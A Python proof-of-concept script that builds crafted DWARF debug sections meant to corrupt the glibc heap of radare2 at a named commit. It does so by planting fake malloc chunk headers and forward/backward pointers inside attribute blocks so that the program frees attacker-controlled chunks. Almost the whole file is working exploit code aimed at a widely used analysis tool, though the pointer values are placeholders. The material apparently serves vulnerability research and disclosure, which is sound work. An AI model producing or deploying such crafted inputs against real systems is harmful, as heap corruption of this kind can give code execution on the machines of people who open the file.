#!/usr/bin/env python3

import struct
from dataclasses import dataclass

'''
    Script to generate an ELF which will corrupt radare2 glibc heap.
    radare2 commit to be used: 61fec9306e6d9e68c326a294624eef5dc84732fb
    the free of the arbitrary mchunks is triggered in libr/anal/dwarf_process.c:750
'''

def uleb128(v: int) -> bytes:
    out = []
    while True:
        b = v & 0x7F
        v >>= 7
        if v:
            b |= 0x80
        out.append(b)
        if not v:
            break
    return bytes(out)


def strz(s: str) -> bytes:
    return s.encode("utf-8") + b"\x00"

DW_TAG_compile_unit = 0x11
DW_CHILDREN_yes     = 0x01
DW_CHILDREN_no      = 0x00
DW_AT_producer      = 0x25
DW_AT_name          = 0x03
DW_FORM_string      = 0x08
DW_TAG_base_type    = 0x24
DW_FORM_block1      = 0xa
DW_AT_description   = 0x5a

@dataclass
class mchunk:
    mchunk_prev_size: int
    mchunk_size: int
    fd: int
    bk: int
    fd_nextsize: int
    bk_nextsize: int

@dataclass
class sequence:
    free_mchunk: mchunk
    malloc_size: int

CONST_MCHUNK_SIZE = 0x40

sequences = [
    sequence(
        free_mchunk = mchunk(
            mchunk_prev_size =  0x11,
            mchunk_size =       CONST_MCHUNK_SIZE,
            fd =                0x3333333333333333,
            bk =                0x4444444444444444,
            fd_nextsize =       0x5555555555555555,
            bk_nextsize =       0x6666666666666666
        ),
        malloc_size = 0x10
    ),
    sequence(
        free_mchunk = mchunk(
            mchunk_prev_size =  0x11,
            mchunk_size =       CONST_MCHUNK_SIZE,
            fd =                0x7777777777777777,
            bk =                0x8888888888888888,
            fd_nextsize =       0x9999999999999999,
            bk_nextsize =       0x1212121212121212
        ),
        malloc_size = 0x10
    ),
    sequence(
        free_mchunk = mchunk(
            mchunk_prev_size =  0x11,
            mchunk_size =       CONST_MCHUNK_SIZE,
            fd =                0x2323232323232323,
            bk =                0x3434343434343434,
            fd_nextsize =       0x4545454545454545,
            bk_nextsize =       0x1212121212121212
        ),
        malloc_size = 0x10
    ),
    # keep adding sequences to create more fake mchunks
    # sequence(
    #     free_mchunk = mchunk(
    #         mchunk_prev_size =  0x11,
    #         mchunk_size =       CONST_MCHUNK_SIZE,
    #         fd =                0x3333333333333333,
    #         bk =                0x4444444444444444,
    #         fd_nextsize =       0x5555555555555555,
    #         bk_nextsize =       0x6666666666666666
    #     ),
    #     malloc_size = 0x10
    # ),
]

def spoof_chunk(chunk: mchunk, extra_padding: int) -> bytes:
    b = bytes()
    payload_len = extra_padding + 16
    # DW_AT_description bytes
    b += bytes([payload_len]) + (b'\x43' * (extra_padding)) + struct.pack("<Q", chunk.mchunk_prev_size) + struct.pack("<Q", chunk.mchunk_size)
    # DW_TAG_base_type bytes
    b += struct.pack("<Q", chunk.fd)
    b += struct.pack("<Q", chunk.bk)
    b += struct.pack("<Q", chunk.fd_nextsize)
    b += struct.pack("<Q", chunk.bk_nextsize)
    b += b'\x00'
    return b

def build_debug_info() -> bytes:
    DUMMY = strz("dummy")

    abbrev = b""

    # Abbrev 1: compile_unit
    abbrev += uleb128(1)
    abbrev += uleb128(DW_TAG_compile_unit)
    abbrev += bytes([DW_CHILDREN_yes])
    abbrev += uleb128(DW_AT_producer) + uleb128(DW_FORM_string)
    abbrev += uleb128(0) + uleb128(0)

    dies = b""
    # abbrev 1
    dies += uleb128(1)
    dies += DUMMY

    ALIGN = 16
    abbnum = 2

    # we need to simulate the arena operation to calculate the offsets.
    arena_data = (0x81 + (len(sequences) * 11))
    arena_padding = 8 - arena_data % 8
    correction = (arena_data + arena_padding) % 16
    extra_padding = correction + 12

    for sequence in sequences:
        abbrev += uleb128(abbnum)
        abbrev += uleb128(DW_TAG_base_type)
        abbrev += bytes([DW_CHILDREN_no])
        abbrev += uleb128(DW_AT_description) + uleb128(DW_FORM_block1)
        abbrev += uleb128(DW_AT_name) + uleb128(DW_FORM_string)
        abbrev += uleb128(DW_AT_name) + uleb128(DW_FORM_string)
        abbrev += uleb128(0) + uleb128(0)
        start = len(dies)
        dies += uleb128(abbnum)
        dies += spoof_chunk(sequence.free_mchunk, extra_padding)
        dies += strz(str(b"\x67") * sequence.malloc_size)
        end = len(dies)
        extra_padding = (end - start) - extra_padding
        extra_padding = (16 - (extra_padding % 16))
        abbnum += 1

    # end of abbreviation table
    abbrev += uleb128(0)
    # end-of-children marker
    dies += uleb128(0)

    # DWARF4 32-bit CU header layout:
    #   unit_length         : u32
    #   version             : u16
    #   debug_abbrev_offset : u32
    #   address_size        : u8
    unit_length = 2 + 4 + 1 + len(dies)
    header  = struct.pack("<I", unit_length)
    header += struct.pack("<H", 4)
    header += struct.pack("<I", 0)
    header += struct.pack("<B", 8)

    return abbrev, (header + dies)

if __name__ == "__main__":
    abbrev, info = build_debug_info()
    with open("data/debug_abbrev.bin", "wb") as f:
        f.write(abbrev)
    with open("data/debug_info.bin", "wb") as f:
        f.write(info)
    print(f"debug_abbrev : {len(abbrev)} bytes → debug_abbrev.bin")
    print(f"debug_info   : {len(info)} bytes  → debug_info.bin")